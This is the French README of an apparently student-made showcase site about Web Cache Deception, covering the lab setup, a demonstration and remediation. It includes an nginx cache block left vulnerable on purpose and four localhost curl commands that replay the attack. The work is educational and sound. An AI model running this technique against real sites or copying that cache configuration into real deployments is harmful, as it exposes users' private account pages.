# Web Cache Deception — procédure & démonstration

Site vitrine pédagogique présentant la faille **Web Cache Deception** (WCD) :
principe, détection, exploitation sur un lab isolé, impact (CVSS) et remédiation.
La page intègre un terminal interactif qui rejoue le PoC et la vidéo de la
démonstration réelle.

Réalisé par **MorganSen** dans le cadre d'un **travail universitaire** (module
Pentest Web). Toute la partie offensive a été menée sur un environnement de test
local et autorisé, jamais sur une cible réelle.

> ⚠️ Rappel légal : l'accès ou le maintien frauduleux dans un système d'information
> tiers est puni par l'article 323-1 du code pénal. La démonstration ci-dessous se
> fait exclusivement sur un lab monté localement, isolé du réseau.

---

## Contenu de ce dépôt

Ce dépôt ne contient **que le site vitrine** (statique, publiable sur GitHub Pages) :

```
index.html     la page unique
styles.css     le thème
script.js      fond animé + terminal interactif (simulation, rien n'est exécuté)
assets/        vidéo de démo + captures
```

Le lab vulnérable, lui, n'est pas publié ici (il n'a d'intérêt qu'exécuté
localement). Sa construction est décrite ci-dessous pour que la démonstration
soit reproductible.

---

## Prévisualiser en local

```bash
python3 -m http.server 9000
# puis ouvrir http://localhost:9000
```

## Mise en ligne (GitHub Pages)

Dépôt poussé → **Settings → Pages → Source : branche `main`, dossier `/root`**.
URL publique de la forme `https://morgansen.github.io/<nom-du-depot>`.

---

## Comment le lab a été construit (pour la démo)

Architecture reproduisant une prod derrière un CDN, en trois conteneurs Docker :

```
   client  →  cache (nginx, type CDN)  →  origine (nginx)  →  php (PHP-FPM, l'appli)
```

**Le point vulnérable n'est pas une faute grossière.** L'origine marque même sa
page privée comme non-cacheable (`Cache-Control: no-store`). Deux conditions se
combinent :

1. **Routing applicatif permissif** (fréquent dans les frameworks) : l'appli
   ignore un suffixe statique dans l'URL, donc `/account/profile.css` tombe sur
   le même contrôleur que `/account`.
2. **Cache mal réglé** : il décide de stocker sur le critère de l'extension d'URL
   et ignore les en-têtes de l'origine :

```nginx
location ~* \.(css|js|png)$ {
    proxy_pass http://origin;
    proxy_cache wcd;
    proxy_ignore_headers Set-Cookie Cache-Control;   # <- la mauvaise décision
}
```

Résultat : une page privée « déguisée » en `.css` finit dans un cache public.

## Le déroulé de la démonstration

Lab lancé localement (Kali + Docker), puis l'attaque en quatre temps :

```bash
# 1. Recon : un .css est mis en cache (MISS puis HIT)
curl -sI http://localhost:8080/assets/style.css | grep -i x-cache-status

# 2. La victime connectée charge l'URL déguisée → le cache stocke sa page privée
curl -s -b "session=VICTIME" http://localhost:8080/account/profile.css

# 3. L'attaquant, sans cookie, relit la page privée dans le cache
curl -s http://localhost:8080/account/profile.css

# 4. Contrôle : sans le déguisement .css, la page n'est pas cachée
curl -s http://localhost:8080/account
```

La vidéo de la section « Preuve » montre ce déroulé en conditions réelles.

## Correctif

Le cache ne doit jamais décider sur l'extension d'URL : cacher uniquement les
vrais statiques (par chemin), respecter `Cache-Control: no-store` de l'origine, et
ne jamais mettre en cache une requête authentifiée. Détail dans la section
« Remédiation » du site.
